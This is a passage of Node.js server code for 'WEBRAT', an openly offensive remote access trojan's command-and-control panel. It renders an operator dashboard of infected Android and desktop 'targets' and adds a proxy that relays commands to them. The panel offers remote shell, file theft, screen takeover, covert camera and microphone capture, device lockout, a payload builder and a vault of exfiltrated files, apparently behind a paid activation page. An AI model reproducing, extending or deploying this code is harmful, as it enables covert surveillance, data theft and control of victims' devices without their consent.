            const durText = f.duration ? ` &bull; DUR: ${f.duration}` : '';
            return `
            <tr>
                <td style="font-family: monospace; color: var(--neon-cyan); vertical-align: middle;">
                    <div>${f.originalName}</div>
                    <div class="c2-timestamp" data-ts="${f.timestamp}" style="font-size: 0.62rem; color: var(--neon-green); opacity: 0.85; margin-top: 2px;">${f.timestamp}</div>
                </td>
                <td style="vertical-align: middle; color: #aaa;">${devLabel}</td>
                <td style="vertical-align: middle; font-family: monospace;">${formatFileSize(f.size)}</td>
                <td class="c2-timestamp" data-ts="${f.timestamp}" style="font-size: 0.68rem; color: #aaa; vertical-align: middle;">${f.timestamp}</td>
                <td style="vertical-align: middle; white-space: nowrap;">
                    <div style="display: inline-flex; align-items: center; gap: 6px;">
                        <a href="/c2/downloads/${f.filename}" download="${f.originalName}" style="background: var(--neon-green); color: #000; padding: 5px 12px; border-radius: 6px; text-decoration: none; font-weight: bold; font-size: 0.65rem; display: inline-block;">DOWNLOAD</a>
                        <button onclick="deleteExfil('${f.id}')" style="background: rgba(255,49,49,0.15) !important; border: 1px solid var(--danger) !important; color: var(--danger) !important; padding: 5px 12px !important; border-radius: 6px !important; font-weight: bold !important; font-size: 0.65rem !important; cursor: pointer; outline: none; margin: 0 !important; width: auto !important; height: auto !important; display: inline-block !important;">DELETE</button>
                    </div>
                </td>
            </tr>
            `;
        }).join('');

    const sidebarHtml = deviceList.length === 0 ?
        '<div class="wr-empty"><b>[ 0 ]</b>NO ACTIVE TARGETS<br>Waiting for agent check-in</div>' :
        deviceList.map(d => {
            const displayName = (d.alias && d.alias.trim()) ? d.alias.trim() : (d.brand || d.deviceId || 'samsung');
            const ageSec = (Date.now() - new Date(d.lastSeen || 0).getTime()) / 1000;
            const status = ageSec < 45 ? 'online' : (ageSec < 300 ? 'idle' : 'offline');
            const statusLabel = status.toUpperCase();
            const rawIp = d.ip || 'N/A';
            const port = d.port || '9191';
            const endpoint = rawIp.includes(':') ? `[${rawIp}]:${port}` : `${rawIp}:${port}`;
            const isDesktopTarget = (d.brand && (d.brand.toLowerCase().includes('win') || d.brand.toLowerCase().includes('darwin') || d.brand.toLowerCase().includes('mac') || d.brand.toLowerCase().includes('linux'))) ||
                                   (d.deviceId && (d.deviceId.toLowerCase().startsWith('win') || d.deviceId.toLowerCase().startsWith('dar') || d.deviceId.toLowerCase().startsWith('lin')));
            const osLabel = isDesktopTarget ? (d.os || 'Desktop') : 'Android ' + (d.os || '16');
            const modelLabel = d.model || 'SM-F731W';
            const aliasAttr = (d.alias || '').replace(/"/g, '&quot;');
            const nameSafe = String(displayName).replace(/</g, '&lt;').replace(/"/g, '&quot;');
            const icon = isDesktopTarget ? '&#128187;' : '&#128241;';
            return `
                <button type="button" class="wr-device" data-id="${d.deviceId}" data-name="${nameSafe}" data-model="${modelLabel}" data-os="${osLabel}" data-brand="${d.brand || 'Unknown'}" data-battery="${d.battery || '100%'}" data-endpoint="${endpoint}" data-seen="${formatTime(d.lastSeen)}" data-alias="${aliasAttr}" data-status="${status}" data-stealth="${d.stealth ? '1' : '0'}" data-desktop="${isDesktopTarget ? '1' : '0'}">
                    <span class="wr-device-avatar">${icon}</span>
                    <span class="wr-device-body">
                        <span class="wr-device-name">${nameSafe}</span>
                        <span class="wr-device-meta">${modelLabel} &middot; ${osLabel}</span>
                    </span>
                    <span class="wr-device-right">
                        <span class="wr-status wr-${status}"><i></i>${statusLabel}</span>
                        <span class="wr-bat">${d.battery || '100%'}</span>
                    </span>
                </button>`;
        }).join('');


    const html = `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>WEBRAT // OPERATOR PANEL</title>
    <link rel="preconnect" href="https://fonts.googleapis.com">
    <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
    <link href="https://fonts.googleapis.com/css2?family=Fira+Code:wght@400;500;700&family=IBM+Plex+Mono:wght@400;500;700&family=JetBrains+Mono:wght@400;500;700&family=Share+Tech+Mono&family=Space+Mono:wght@400;700&family=VT323&display=swap" rel="stylesheet">
    <link rel="stylesheet" href="/c2/webrat.css?v=${Date.now()}">
</head>
<body class="wr-body">

    <header class="wr-top">
        <div class="wr-brand">
            <span class="wr-brand-mark"></span>
            <span class="wr-brand-name">WEBRAT</span>
            <span class="wr-brand-sub">C2 Operator Panel</span>
        </div>
        <div class="wr-top-spacer"></div>
        <div class="wr-top-status">RELAY <b>ONLINE</b> &nbsp;/&nbsp; TZ <span id="c2-tz-display">${getLocalTimezoneDisplay()}</span></div>
        <button type="button" class="wr-theme-btn" id="wr-theme-toggle" title="Appearance">
            <svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><circle cx="12" cy="12" r="3"/><path d="M19.4 15a1.65 1.65 0 0 0 .33 1.82l.06.06a2 2 0 1 1-2.83 2.83l-.06-.06a1.65 1.65 0 0 0-1.82-.33 1.65 1.65 0 0 0-1 1.51V21a2 2 0 1 1-4 0v-.09a1.65 1.65 0 0 0-1-1.51 1.65 1.65 0 0 0-1.82.33l-.06.06a2 2 0 1 1-2.83-2.83l.06-.06a1.65 1.65 0 0 0 .33-1.82 1.65 1.65 0 0 0-1.51-1H3a2 2 0 1 1 0-4h.09a1.65 1.65 0 0 0 1.51-1 1.65 1.65 0 0 0-.33-1.82l-.06-.06a2 2 0 1 1 2.83-2.83l.06.06a1.65 1.65 0 0 0 1.82.33h.01a1.65 1.65 0 0 0 1-1.51V3a2 2 0 1 1 4 0v.09a1.65 1.65 0 0 0 1 1.51 1.65 1.65 0 0 0 1.82-.33l.06-.06a2 2 0 1 1 2.83 2.83l-.06.06a1.65 1.65 0 0 0-.33 1.82v.01a1.65 1.65 0 0 0 1.51 1H21a2 2 0 1 1 0 4h-.09a1.65 1.65 0 0 0-1.51 1z"/></svg>
            Appearance
        </button>
        <div class="wr-counter" id="wr-device-counter" title="Connected devices">
            <span class="wr-counter-dot"></span>
            <span class="wr-counter-num">${onlineCount}</span>
            <span class="wr-counter-cap">Devices<br>Connected</span>
        </div>
    </header>

    <div class="wr-theme-pop" id="wr-theme-pop">
        <div class="wr-theme-head">
            <span>Appearance</span>
            <button type="button" id="wr-theme-close" aria-label="Close">&times;</button>
        </div>
        <div class="wr-theme-row">
            <label for="wr-accent-pick">Accent color</label>
            <input type="color" id="wr-accent-pick" value="#e63946">
        </div>
        <div class="wr-theme-row">
            <label>Presets</label>
            <div class="wr-swatches">
                <button class="wr-swatch" data-accent="#e63946" style="background:#e63946" title="WebRAT Red"></button>
                <button class="wr-swatch" data-accent="#ff6b1a" style="background:#ff6b1a" title="Ember"></button>
                <button class="wr-swatch" data-accent="#39d98a" style="background:#39d98a" title="Moss"></button>
                <button class="wr-swatch" data-accent="#4fc0d2" style="background:#4fc0d2" title="Teal"></button>
                <button class="wr-swatch" data-accent="#9b7bff" style="background:#9b7bff" title="Violet"></button>
                <button class="wr-swatch" data-accent="#e9b949" style="background:#e9b949" title="Ochre"></button>
            </div>
        </div>
        <div class="wr-theme-row">
            <label for="wr-font-pick">Font</label>
            <select id="wr-font-pick">
                <option value="'JetBrains Mono','Cascadia Mono',Consolas,monospace">JetBrains Mono</option>
                <option value="'Share Tech Mono',monospace">Share Tech Mono</option>
                <option value="'Fira Code',Consolas,monospace">Fira Code</option>
                <option value="'IBM Plex Mono',monospace">IBM Plex Mono</option>
                <option value="'Space Mono',monospace">Space Mono</option>
                <option value="'VT323',monospace">VT323 (pixel)</option>
                <option value="'Cascadia Mono',Consolas,'Courier New',monospace">Cascadia / Consolas</option>
                <option value="monospace">WebRAT (monospace)</option>
            </select>
        </div>
        <div class="wr-theme-row">
            <label for="wr-bg-pick">Background</label>
            <input type="color" id="wr-bg-pick" value="#0a0a0a">
        </div>
        <div class="wr-theme-row">
            <label for="wr-bg-url">Image URL</label>
            <input type="text" id="wr-bg-url" placeholder="https://...">
        </div>
        <div class="wr-theme-row">
            <label for="wr-bg-file">Image file</label>
            <input type="file" id="wr-bg-file" accept="image/*" style="display:none">
            <button type="button" class="wr-btn wr-btn-ghost" id="wr-bg-file-btn" style="height:28px!important;min-height:28px!important;padding:0 10px!important;font-size:.55rem!important">Choose...</button>
        </div>
        <div class="wr-theme-actions">
            <button type="button" class="wr-btn" id="wr-theme-reset">Reset</button>
            <button type="button" class="wr-btn wr-btn-primary" id="wr-theme-apply">Apply</button>
        </div>
    </div>

    <main class="wr-layout">
        <aside class="wr-sidebar">
            <div class="wr-side-head">
                <span class="wr-side-title">Devices</span>
                <span class="wr-side-count" id="wr-side-count">${onlineCount} online / ${deviceList.length} total</span>
            </div>
            <label class="wr-side-search">
                <svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="#7a7a88" stroke-width="2"><circle cx="11" cy="11" r="7"/><path d="M20 20l-3.5-3.5"/></svg>
                <input id="wr-search" type="text" placeholder="Filter devices..." autocomplete="off">
            </label>
            <div class="wr-list" id="wr-device-list">
                ${sidebarHtml}
            </div>
            <div class="wr-side-foot">
                <span>K4N3CO.LABS &middot; 2026</span>
                <button class="wr-btn wr-btn-ghost" onclick="location.reload()">Refresh</button>
            </div>
        </aside>

        <section class="wr-main">
            <div class="wr-detail-empty" id="wr-detail-empty">
                <div class="wr-glyph">//</div>
                <p>Select a device to open session controls</p>
            </div>

            <div id="wr-detail" style="display:none">
                <div class="wr-detail-head">
                    <div class="wr-detail-avatar">&#128241;</div>
                    <div class="wr-detail-title">
                        <h1 id="wr-d-name">DEVICE</h1>
                        <div class="wr-detail-sub">
                            <span class="wr-h-id">--</span>
                            <span class="wr-sep"></span>
                            <span class="wr-h-model">--</span>
                            <span class="wr-sep"></span>
                            <span class="wr-h-os">--</span>
                        </div>
                    </div>
                    <div class="wr-detail-actions">
                        <a class="wr-btn wr-btn-orange" id="wr-launch-current" href="#" target="_blank" rel="noopener">Open Session</a>
                        <button class="wr-btn wr-btn-ghost" onclick="renameDevice((document.querySelector('.wr-device.wr-selected')||{}).dataset?.id || '', (document.querySelector('.wr-device.wr-selected')||{}).dataset?.alias || '')">Rename</button>
                    </div>
                </div>

                <nav class="wr-tabs">
                    <button class="wr-tab wr-active" data-tab="info"><span class="wr-tab-ico">&#9679;</span>Information</button>
                    <button class="wr-tab" data-tab="terminal" data-proxy="/proxy/terminal"><span class="wr-tab-ico">&#9002;</span>Terminal</button>
                    <button class="wr-tab" data-tab="files" data-proxy="/proxy/files"><span class="wr-tab-ico">&#128193;</span>Files</button>
                    <button class="wr-tab" data-tab="screen" data-proxy="/proxy/ghost"><span class="wr-tab-ico">&#9635;</span>Screen</button>
                    <button class="wr-tab" data-tab="camera" data-proxy="/proxy/camera"><span class="wr-tab-ico">&#9673;</span>Camera</button>
                    <button class="wr-tab" data-tab="export" data-proxy="/proxy/files"><span class="wr-tab-ico">&#8689;</span>Export</button>
                    <button class="wr-tab" data-tab="build" data-proxy="/proxy/build"><span class="wr-tab-ico">&#9881;</span>Build</button>
                    <button class="wr-tab" data-tab="scripts" data-proxy="/proxy/scripts"><span class="wr-tab-ico">&#9000;</span>Scripts</button>
                    <button class="wr-tab" data-tab="activation" data-proxy="/proxy/activation"><span class="wr-tab-ico">&#10003;</span>Activation</button>
                </nav>

                <div class="wr-panel wr-active" data-panel="info">
                    <div class="wr-section-label">Device &amp; Agent Information</div>
                    <div class="wr-grid">
                        <div class="wr-cell"><span class="wr-cell-k">Device Name</span><span class="wr-cell-v" id="wr-d-alias">--</span></div>
                        <div class="wr-cell"><span class="wr-cell-k">Device ID</span><span class="wr-cell-v" id="wr-d-id">--</span></div>
                        <div class="wr-cell"><span class="wr-cell-k">Brand</span><span class="wr-cell-v" id="wr-d-brand">--</span></div>
                        <div class="wr-cell"><span class="wr-cell-k">Model</span><span class="wr-cell-v" id="wr-d-model">--</span></div>
                        <div class="wr-cell"><span class="wr-cell-k">Operating System</span><span class="wr-cell-v" id="wr-d-os">--</span></div>
                        <div class="wr-cell"><span class="wr-cell-k">Battery</span><span class="wr-cell-v wr-accent" id="wr-d-battery">--</span></div>
                        <div class="wr-cell"><span class="wr-cell-k">Endpoint</span><span class="wr-cell-v" id="wr-d-endpoint">--</span></div>
                        <div class="wr-cell"><span class="wr-cell-k">Status</span><span class="wr-cell-v" id="wr-d-status">--</span></div>
                        <div class="wr-cell"><span class="wr-cell-k">Profile</span><span class="wr-cell-v wr-accent" id="wr-d-profile">--</span></div>
                        <div class="wr-cell"><span class="wr-cell-k">Last Check-In</span><span class="wr-cell-v" id="wr-d-seen">--</span></div>
                        <div class="wr-cell"><span class="wr-cell-k">Desktop Target</span><span class="wr-cell-v" id="wr-d-desktop">--</span></div>
                    </div>

                    <div class="wr-section-label">Quick Actions</div>
                    <div class="wr-tab-launch">
                        <button class="wr-btn wr-btn-danger" onclick="dispatchQuickCommand((document.querySelector('.wr-device.wr-selected')||{}).dataset?.id || '', 'blackout')">Toggle Blackout</button>
                        <button class="wr-btn wr-btn-danger" onclick="dispatchQuickCommand((document.querySelector('.wr-device.wr-selected')||{}).dataset?.id || '', 'lock')">Toggle Lock</button>
                        <button class="wr-btn" onclick="dispatchQuickCommand((document.querySelector('.wr-device.wr-selected')||{}).dataset?.id || '', 'flashlight')">Flashlight</button>
                        <button class="wr-btn" onclick="dispatchQuickCommand((document.querySelector('.wr-device.wr-selected')||{}).dataset?.id || '', 'mic')">Record Mic (60s)</button>
                        <button class="wr-btn" onclick="dispatchQuickCommand((document.querySelector('.wr-device.wr-selected')||{}).dataset?.id || '', 'volume')">Max Volume</button>
                        <button class="wr-btn" onclick="dispatchQuickCommand((document.querySelector('.wr-device.wr-selected')||{}).dataset?.id || '', 'photo')">Quick Photo</button>
                    </div>
                </div>

                <div class="wr-panel" data-panel="terminal">
                    <div class="wr-tab-note">
                        <h4>Terminal</h4>
                        <p>Opens the target's shell interface through the relay tunnel. The session is bound to the device selected in the sidebar.</p>
                        <div class="wr-tab-launch">
                            <button class="wr-btn wr-btn-primary" data-open-proxy="/proxy/terminal">Launch Terminal</button>
                        </div>
                        <div class="wr-tab-output" style="margin-top:16px"></div>
                    </div>
                </div>

                <div class="wr-panel" data-panel="files">
                    <div class="wr-tab-note">
                        <h4>Files</h4>
                        <p>Browse and pull files from the target filesystem. All existing <code>/files</code> and <code>/proxy/files</code> endpoints remain unchanged.</p>
                        <div class="wr-tab-launch">
                            <button class="wr-btn wr-btn-primary" data-open-proxy="/proxy/files">Open File Manager</button>
                        </div>
                        <div class="wr-tab-output" style="margin-top:16px"></div>
                    </div>
                </div>

                <div class="wr-panel" data-panel="screen">
                    <div class="wr-tab-note">
                        <h4>Screen</h4>
                        <p>Live screen streaming and touch control through the existing ghost-screen module.</p>
                        <div class="wr-tab-launch">
                            <button class="wr-btn wr-btn-primary" data-open-proxy="/proxy/ghost">Start Screen Session</button>
                        </div>
                        <div class="wr-tab-output" style="margin-top:16px"></div>
                    </div>
                </div>

                <div class="wr-panel" data-panel="camera">
                    <div class="wr-tab-note">
                        <h4>Camera</h4>
                        <p>Capture from front or rear camera using the target's existing camera routes.</p>
                        <div class="wr-tab-launch">
                            <button class="wr-btn wr-btn-primary" data-open-proxy="/proxy/camera">Open Camera</button>
                        </div>
                        <div class="wr-tab-output" style="margin-top:16px"></div>
                    </div>
                </div>

                <div class="wr-panel" data-panel="export">
                    <div class="wr-tab-note">
                        <h4>Export</h4>
                        <p>All captured files land in the exfil vault below. Use the vault table to download or delete payloads per device.</p>
                        <div class="wr-tab-launch">
                            <button class="wr-btn wr-btn-primary" data-open-proxy="/proxy/files">Open Exfil Sources</button>
                            <button class="wr-btn" onclick="document.getElementById('wr-vault').scrollIntoView({behavior:'smooth'})">Jump To Vault</button>
                        </div>
                        <div class="wr-tab-output" style="margin-top:16px"></div>
                    </div>
                </div>

                <div class="wr-panel" data-panel="build">
                    <div class="wr-tab-note">
                        <h4>Build</h4>
                        <p>Agent builder controls. The existing build routes and payload generation endpoints are preserved.</p>
                        <div class="wr-tab-launch">
                            <button class="wr-btn wr-btn-primary" data-open-proxy="/proxy/build">Open Builder</button>
                        </div>
                        <div class="wr-tab-output" style="margin-top:16px"></div>
                    </div>
                </div>

                <div class="wr-panel" data-panel="scripts">
                    <div class="wr-tab-note">
                        <h4>Scripts</h4>
                        <p>Automation scripts and batch command chains for the selected device.</p>
                        <div class="wr-tab-launch">
                            <button class="wr-btn wr-btn-primary" data-open-proxy="/proxy/scripts">Open Scripts</button>
                        </div>
                        <div class="wr-tab-output" style="margin-top:16px"></div>
                    </div>
                </div>

                <div class="wr-panel" data-panel="activation">
                    <div class="wr-tab-note">
                        <h4>Activation</h4>
                        <p>Subscription / activation code management. Paste the operator key to unlock the panel modules.</p>
                        <div class="wr-tab-launch">
                            <button class="wr-btn wr-btn-primary" data-open-proxy="/proxy/activation">Open Activation</button>
                        </div>
                        <div class="wr-tab-output" style="margin-top:16px"></div>
                    </div>
                </div>
            </div>

            <div class="wr-vault" id="wr-vault">
                <div class="wr-vault-head">
                    <span class="wr-vault-title">Exfiltrated Data Vault</span>
                    <span class="wr-vault-total">TOTAL PAYLOADS: <b>${exfiltratedFiles.length}</b></span>
                </div>
                <div class="wr-table-wrap">
                    <table class="wr-table">
                        <thead>
                            <tr>
                                <th>File Name</th>
                                <th>Target Device</th>
                                <th>Size</th>
                                <th>Timestamp</th>
                                <th>Action</th>
                            </tr>
                        </thead>
                        <tbody>
                            ${exfiltratedFiles.length === 0 ? '<tr><td colspan="5" style="text-align:center;color:#7a7a88;padding:22px">NO EXFILTRATED DATA RECEIVED YET</td></tr>' : exfiltratedFiles.map(f => {
                                const devObj = devices.get(f.deviceId);
                                const devLabel = devObj ? ((devObj.alias && devObj.alias.trim()) ? devObj.alias.trim() : (devObj.brand || f.deviceId)) : f.deviceId;
                                return '<tr>' +
                                    '<td><a class="wr-file-a" href="/c2/downloads/' + f.filename + '" download="' + f.originalName + '">' + f.originalName + '</a></td>' +
                                    '<td>' + devLabel + '</td>' +
                                    '<td>' + formatFileSize(f.size) + '</td>' +
                                    '<td>' + f.timestamp + '</td>' +
                                    '<td><a class="wr-btn wr-btn-orange" href="/c2/downloads/' + f.filename + '" download="' + f.originalName + '">Download</a> ' +
                                    "<button class='wr-btn wr-btn-danger' onclick=&quot;deleteExfil('" + f.id + "')&quot;>Delete</button></td>" +
                                    '</tr>';
                            }).join('')}
                        </tbody>
                    </table>
                </div>
            </div>
        </section>
    </main>

    <footer class="wr-foot">
        <span>&copy; K4N3CO.LABS 2026 &nbsp;//&nbsp; Push the Limits</span>
        <span>"The ones who MIND don't matter... The ones who MATTER don't mind..."</span>
    </footer>

    <div id="wr-toast"></div>

    <script>
    function showToast(e, t = "info") {
        if (window.wrToast) { window.wrToast(String(e).replace(/<[^>]*>/g, ''), t === "error" ? "error" : "ok"); return; }
        alert(String(e).replace(/<[^>]*>/g, ''));
    }

    function renameDevice(deviceId, currentAlias) {
        if (!deviceId) { showToast('Select a device first', 'error'); return; }
        const newName = prompt('Enter custom name/alias for target device:', currentAlias || '');
        if (newName !== null) {
            fetch('/api/rename-device', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ deviceId: deviceId, alias: newName.trim() })
            })
            .then(r => r.json())
            .then(data => {
                if (data.success) {
                    showToast("DEVICE_RENAMED", "ok");
                    setTimeout(() => location.reload(), 800);
                } else {
                    showToast('Failed to update name: ' + (data.error || 'Unknown error'), "error");
                }
            })
            .catch(err => showToast('Network error updating device name.', "error"));
        }
    }

    function dispatchQuickCommand(deviceId, action) {
        if (!action) return;
        if (!deviceId) { showToast('Select a device first', 'error'); return; }
        let path = '/';
        let label = '';
        if (action === 'mic') { path = '/audio/mic/start?duration=60'; label = 'Record Mic (60s)'; }
        else if (action === 'flashlight') { path = '/device/flashlight'; label = 'Toggle Flashlight'; }
        else if (action === 'blackout') { path = '/ghost/interact?action=blackout'; label = 'Toggle Blackout'; }
        else if (action === 'lock') { path = '/ghost/lock'; label = 'Toggle System Lock'; }
        else if (action === 'volume') { path = '/device/max-volume'; label = 'Max Volume & Alarm'; }
        else if (action === 'photo') { path = '/camera/photo?cam=0'; label = 'Quick Photo (Rear)'; }

        const fullUrl = '/proxy' + path + (path.includes('?') ? '&' : '?') + 'deviceId=' + encodeURIComponent(deviceId);
        fetch(fullUrl)
            .then(r => {
                if (r.ok) {
                    showToast('[DISPATCH_SUCCESS] Command "' + label + '" executed.', 'ok');
                    setTimeout(() => location.reload(), 2000);
                } else {
                    showToast('Dispatch failed (Status ' + r.status + ')', 'error');
                }
            })
            .catch(err => showToast('Network error dispatching command.', 'error'));
    }

    function deleteExfil(id) {
        if (confirm('Permanently delete this exfiltrated payload file from C2 Vault?')) {
            fetch('/api/delete-exfil', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ id })
            })
            .then(r => r.json())
            .then(data => {
                if (data.success) {
                    showToast("PAYLOAD_DELETED", "ok");
                    setTimeout(() => location.reload(), 800);
                } else {
                    showToast('Failed to delete file: ' + (data.error || 'Unknown error'), "error");
                }
            })
            .catch(err => showToast('Network error deleting file.', "error"));
        }
    }
    </script>
    <script src="/c2/webrat.js?v=${Date.now()}"></script>
</body>
</html>`;

    res.send(html);
});

// Catch-All Device Proxy Handler (Proxies all module tabs: /terminal, /ghost, /camera, /gps, /files, /sms, etc.)
app.all('*', (req, res) => {
    if (req.path === '/favicon.ico') return res.status(404).end();

    let deviceId = req.query.deviceId;
    if (!deviceId && req.headers.cookie) {
        deviceId = getCookie(req.headers.cookie, 'c2_target_device');
    }
    if (!deviceId) {
        deviceId = lastActiveDeviceId;
    }

    if (!deviceId && devices.size > 0) {
        let latestDevice = null;
        let latestTime = 0;
        for (const [id, dev] of devices.entries()) {
            const t = new Date(dev.lastSeen || 0).getTime();
            if (t > latestTime) {
                latestTime = t;
                latestDevice = id;
            }
        }
        deviceId = latestDevice || Array.from(devices.keys())[0];
	}

    if (deviceId) {
        lastActiveDeviceId = deviceId;
        res.setHeader('Set-Cookie', `c2_target_device=${encodeURIComponent(deviceId)}; Path=/; SameSite=Lax`);
    }

    const requestId = Math.random().toString(36).substring(7);
    let relayPath = req.originalUrl.replace('/proxy', '') || '/';
    if (!relayPath.startsWith('/')) relayPath = '/' + relayPath;

    pendingResponses.set(requestId, { res, path: relayPath, deviceId });

    let requestBody = '';
    const contentType = req.headers['content-type'] || '';
    if (req.method === 'POST' || req.method === 'PUT' || req.method === 'PATCH') {
        if (typeof req.body === 'string') {
            requestBody = req.body;
        } else if (req.body && typeof req.body === 'object') {
            if (contentType.includes('application/json')) {
                requestBody = JSON.stringify(req.body);
            } else {
                requestBody = new URLSearchParams(req.body).toString();
            }
        }
    }

    const cmdObj = {
        type: 'request',
        id: requestId,
        method: req.method,
        path: relayPath,
        cookie: req.headers.cookie || '',
        headers: {
            'Cookie': req.headers.cookie || '',
            'Content-Type': contentType || 'application/x-www-form-urlencoded'
        },
        body: requestBody,
        contentType: contentType || 'application/x-www-form-urlencoded'
    };

    dispatchCommand(deviceId, cmdObj);

    setTimeout(() => {
        if (pendingResponses.has(requestId)) {
            pendingResponses.delete(requestId);
            if (!res.headersSent) res.status(504).send('<!DOCTYPE html><html><body style="background:#02080d;color:#ff3131;font-family:monospace;padding:40px;text-align:center;"><h2>TUNNEL_GATEWAY_TIMEOUT</h2><p>Device is offline or not polling.</p></body></html>');
        }
    }, 25000);
});

const http = require('http');
const WebSocket = require('ws');

const server = http.createServer(app);
const wss = new WebSocket.Server({ server, path: '/ws' });

// 25s Ping/Pong Keep-Alive Interval to prevent Render / Railway / Fly.io proxy timeouts
const wsKeepAliveInterval = setInterval(() => {
    wss.clients.forEach(ws => {
        if (ws.isAlive === false) return ws.terminate();
        ws.isAlive = false;
        ws.ping();
    });
}, 25000);

wss.on('connection', (ws) => {
    ws.isAlive = true;
    ws.on('pong', () => { ws.isAlive = true; });
});

wss.on('close', () => {
    clearInterval(wsKeepAliveInterval);
});

server.listen(PORT, '0.0.0.0', () => {
    console.log(`[LAB-RATS C2 BACKEND] Listening on port ${PORT}`);
});
